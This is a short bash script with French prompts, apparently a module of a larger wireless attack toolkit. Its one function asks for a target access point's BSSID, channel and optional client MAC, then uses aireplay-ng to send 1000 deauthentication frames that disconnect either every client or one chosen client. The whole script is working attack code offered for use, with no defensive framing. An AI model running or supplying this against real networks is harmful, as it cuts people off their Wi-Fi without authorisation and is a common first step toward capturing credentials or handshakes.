#!/bin/bash

# Attaques de désauthentification

function launch_deauth_attack() {
    echo ""
    read -p "Entrez le BSSID de la cible : " bssid
    read -p "Entrez le canal : " channel
    read -p "Entrez l'adresse MAC du client (vide = global) : " client

    log_event "INFO" "Préparation de l’attaque – BSSID=$bssid | Client=${client:-All} | Channel=$channel"


    echo "[*] Passage au canal $channel..."
    iw "$iface" set channel "$channel"

    if [[ -z "$client" ]]; then
        echo "[*] Attaque globale en cours..."
        aireplay-ng --deauth 1000 -a "$bssid" "$iface"
    else
        echo "[*] Attaque ciblée en cours..."
        aireplay-ng --deauth 1000 -a "$bssid" -c "$client" "$iface"
    fi

    log_deauth "$bssid" "$client"
}
